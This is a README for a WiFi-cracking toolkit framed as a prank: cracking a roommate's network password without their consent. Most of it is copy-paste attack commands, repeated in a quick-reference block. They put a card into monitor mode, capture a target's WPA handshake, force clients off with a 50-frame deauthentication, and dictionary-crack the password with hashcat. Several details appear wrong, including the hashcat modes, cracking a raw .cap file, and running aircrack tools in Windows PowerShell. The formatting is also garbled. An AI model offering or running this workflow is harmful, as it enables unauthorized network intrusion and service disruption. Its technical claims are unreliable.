# 🕵️‍♂️ Offline WiFi Cracking Suite – The "Pizza Thief" Edition
### *Ethical Hacking Made Self-Sufficient*

> **👨‍🍳 Scenario:** You ate your roommate's last slice of pizza — and they changed the WiFi password before leaving for the weekend.  
> They left one clue on the fridge: *"You know what you did."*  
> Crack the password before your data runs out! 😈

---

## 📦 What This Suite Does

| Goal | How We Do It | Offline? |
|------|---------------|----------|
| **Capture Handshake** | `airmon-ng` + `airodump-ng` | ✅ 99% Yes (Live USB) |
| **Crack Password** | `hashcat` + `rockyou_uzb.txt` | ✅ 100% Offline |
| **Inspect Traffic** | `wireshark` or Python Analyzer | ✅ 100% Offline |
| **Python Testing** | Your custom `.py` + `.html` tools | ✅ 100% Offline |

---

## 🚀 Quick Start (3 Steps)

### **Step 1: Prepare Your USB (Windows)**

You only need to do this once. Download tools, mount ISO, and write to USB.

```powershell
# Folder Structure on Windows
mkdir C:\Tools\Ubuntu_Live_Toolbox
cd C:\Tools\Ubuntu_Live_Toolbox

# 1. Copy your wordlist into the folder
Copy-Item "C:\Users\bryce\Desktop\Greatwhite\rockyou_uzb.txt" . -Force

# 2. Download Linux Binaries (Optional, if not using ISO install)
wget -O hashcat-linux.zip "https://hashcat.net/wiki/doku.php?id=download_hashcat_linux_x64"
Step 2: Boot into Ubuntu Live Mode
Plug in your USB to a Linux machine (or Windows with virtualization).

Boot into "Try Ubuntu" mode (don't install yet).

Open Terminal and run:


Copy
bash
sudo apt update && sudo apt upgrade   # One-time setup only!
Step 3: Capture & Crack
Open 3 terminal windows for this process.

Step	Terminal Window	Command
A: Monitor Mode	All Windows	sudo airmon-ng start wlan0
B: Capture (Window 1)	Terminal 1	sudo airodump-ng wlan0mon -c 6 --bssid TARGET_BSSID -w capture.cap
C: Trigger Reconnect (Window 2)	Terminal 2	sudo aireplay-ng --deauth 50 --bssid TARGET_BSSID wlan0mon
D: Crack It! (Window 3)	Terminal 3	hashcat -m 25000 capture.cap /home/ubuntu/tools/rockyou_uzb.txt
⚠️ Note: Watch Terminal 1 for the text Handshake! before stopping capture.

📁 Project Structure (What's in the Repo?)
Here is exactly what files belong in your GitHub repository to make it professional:


Copy
pizza-thief-tools/
│
├── README.md                    # This file!
├── LICENSE                      # MIT License
│
├── tools/                       # Core binaries (Linux)
│   ├── aircrack-ng/             # airmon, airodump, aireplay
│   └── hashcat-linux/           # Hashcat binary for Linux Live USB
│
├── python_scripts/              # Your unique offline tools!
│   ├── minimal_server.py        # Python HTTP server (offline)
│   ├── offline_webshark.html    # Browser-based PCAP analyzer
│   └── pcap_analyzer.py         # Optional: Python CLI tool
│
├── wordlists/                   # Dictionaries for cracking
│   └── rockyou_uzb.txt          # Your custom 15MB list
│
├── guides/                      # Step-by-step instructions
│   ├── quick_start.sh           # Automation script
│   ├── wifi_crack_guide_linux.txt
│   └── wifi_crack_guide_windows.txt
│
└── advanced_methods.md          # Deauth, ARP Spoofing, etc.
🛠️ Installation & Setup
Linux (Live USB)
If you want a full Linux environment with tools pre-installed:


Copy
```bash
# Inside Ubuntu Live Mode
sudo apt install -y aircrack-ng hashcat wireshark tshark
```
Windows
If using your custom Python scripts for offline testing:


Copy
powershell
cd C:\Tools\Ubuntu_Live_Toolbox\tools\
python minimal_server.py       # Creates test .cap file
wireshark.exe capture.cap      # Inspect with GUI
🧪 Testing Your Setup (Quick Check)
Verify everything works before starting a long attack.

Test	Command	Expected Output
Tools Installed	which airodump-ng	/usr/bin/airodump-ng ✅
WiFi in Monitor Mode	ip link show	wlan0mon:UP ✅
HashCat Works	hashcat --version	Version number displayed ✅
Wordlist Exists	wc -l rockyou_uzb.txt	~15,000 lines ✅
🐛 Troubleshooting (Common Issues)
Issue	Fix	Command to Try
"No hashes loaded"	Check file size: ls -lh capture.cap	Should be >50KB minimum
WiFi Card Not in Monitor Mode	Reboot with new ISO or check kernel support	sudo airmon-ng start wlan0
HashCat Wrong Mode	Match mode to packet type	-m 25000 (WPA/WPA2) vs -m 21894 (PMKID)
"File not found"	Check exact .cap filename case-sensitive!	ls -lh *.cap*
🎯 Pro Tips for Success
Hardware Matters: Use Intel WiFi cards (AX200/7260) for best compatibility.
Battery Life: Keep your USB plugged in while capturing large files.
Python Testing: Your custom .py + .html tools work great for offline debugging!
Persistence Mode: Enable in Rufus/Ventoy so settings survive reboot.
📄 License & Community

Copy
MIT License – Free to use, modify, and share.
GitHub: pizza-thief-tools
Email: [Your Email]
💬 Join the Community:

Found a bug? Have a new attack mode? Fork this repo & create an issue! 🛠️

⚡ Quick Reference (Copy/Paste This!)
Save this block for quick access later.

Linux Commands:

Copy
bash
# === Terminal 1: Capture ===
sudo airodump-ng wlan0mon -c CH --bssid BSSID -w capture.cap

# === Terminal 2: Trigger Reconnect ===
sudo aireplay-ng --deauth 50 --bssid BSSID wlan0mon

# === Terminal 3: Crack It! ===
hashcat -m 25000 -a 0 capture.cap /home/ubuntu/tools/rockyou_uzb.txt
Windows PowerShell (Same Workflow):

Copy
powershell
cd C:\Tools\Ubuntu_Live_Toolbox\tools\
.\airmon-ng start wlan0
.\airodump-ng wlan0mon -c CH --bssid BSSID -w capture.cap
.\hashcat -m 25000 -a 0 capture.cap wordlist.txt
🎉 Final Notes
Ethical Use Only: This suite is designed to test your own networks first.

After the pizza incident, you recovered your network and became the best roommate ever (pizza included). 🍕🔑

Happy Hacking! 🚀
